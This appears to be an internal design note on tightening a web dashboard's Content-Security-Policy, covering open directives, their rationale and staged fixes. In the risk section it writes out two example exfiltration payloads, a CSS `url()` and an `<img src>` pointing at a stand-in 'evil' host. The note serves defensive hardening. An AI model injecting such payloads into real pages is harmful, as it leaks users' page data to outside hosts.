# Dashboard CSP: what is open, why, and how to close it

Owner: C2 (render.yaml, apps/web). Origin: C4's nit on #967. Docs only: this changes no header.

## Where we are

`levyrail-web` (`render.yaml`, header rule `/*`):

```
default-src 'self'; script-src 'self' https://challenges.cloudflare.com;
frame-src https://challenges.cloudflare.com; connect-src 'self';
img-src 'self' data: https:; style-src 'self' 'unsafe-inline'; base-uri 'none';
form-action 'self'; object-src 'none'; frame-ancestors 'none'
```

The landing site (`infra/landing/public/_headers`) is already strict (`img-src 'self'`,
`style-src 'self'`) and is not part of this list.

Two directives are wider than we would like on the dashboard:

| Directive                   | Why it is open today                                                                                                                                                                                                                                       | What it allows                                                                                                 |
| --------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------- |
| `img-src https:`            | The white-label client report shows the agency's own logo (`logo_url`, F3 §3). The API stores only `https` URLs of at most 500 characters.                                                                                                                 | A GET to any https host, with the URL chosen by whoever can write markup that reaches an image or CSS `url()`. |
| `style-src 'unsafe-inline'` | Possibly the React `style` props (`ClientReport.tsx` sets `--accent`; `WalletEditor.tsx` sets `display: block`). **Not proven**: React applies `style` props through the CSSOM, which CSP does not block, so this may be left over from the first version. | Inline `<style>` blocks and `style=""` attributes in markup.                                                   |

## The one risk they make together

Either directive alone is low risk. Together they give one exfiltration path **if** an attacker
ever gets HTML or CSS injected into a dashboard page: inline CSS (`background:url(https://evil/?x)`)
or an `<img src="https://evil/?x">` can send page content, or attribute values chosen by CSS
selectors, to a host we do not control. `connect-src 'self'` and `script-src` do not stop that.

There is no known injection path today: `apps/web/src` has no `dangerouslySetInnerHTML`; React
escapes text; `accent_color` is validated as `#rrggbb` (API and web); `logo_url` is validated as an
https URL and only ever used as an `<img src>`; the report footer is rendered as text. This is
defence in depth, not a bug.

## How to close it (in this order, each step its own small PR)

1. **Find out whether `'unsafe-inline'` is needed at all.** Build `apps/web`, serve `dist` with the
   CSP above minus `'unsafe-inline'`, click through the screens (sign-in, actions, policy, wallet,
   report with and without branding) and read the browser console for `Refused to apply inline
style`. Needs no staging, only a local static server with the header. If the console is clean,
   remove `'unsafe-inline'` from `render.yaml` and extend the `infra/test/render-blueprint.test.ts`
   pin (it already pins every directive). If something is refused, replace that `style` prop with a
   class or a CSS variable set on a class, and repeat. Do not use a nonce or hash first: a
   static site has no per-response nonce, and hashes break on each build.
2. **Narrow `img-src` only after step 1.** Browsers enforce every CSP header they receive, so
   a second, wider rule for `/report*` cannot widen the `/*` rule: the result is the intersection.
   Render also matches paths by glob, so `/*` cannot exclude one path. Realistic options, each
   needing a decision (and an ADR if it changes the report or the API):
   - (a) Keep `https:` and accept the risk, now that step 1 removes the inline-CSS half of it.
   - (b) Store the logo ourselves (upload, size and type limits, served from `'self'`): `img-src
'self' data:` and no outbound image request at all. A new surface (storage, content-type
     checks, SVG scripts), so it is a feature, not a header.
   - (c) Proxy the logo through the API: avoid unless the fetch is hardened against SSRF.
     Recommendation: (a) until a customer asks for a stricter policy, then (b).
3. **Add `Content-Security-Policy-Report-Only` with a `report-uri`** only when there is somewhere
   to receive the reports; until then it would only add noise.

## Not on this list

- `frame-src https://challenges.cloudflare.com` and `script-src https://challenges.cloudflare.com`:
  required by Turnstile (ADR-005 §2.6), the only third party.
- `form-action 'self'` on the dashboard: OAuth sign-in posts to our own API route, which then redirects
  to the provider. Some browsers also apply `form-action` to that redirect, so test a real Google and
  GitHub sign-in before touching it.
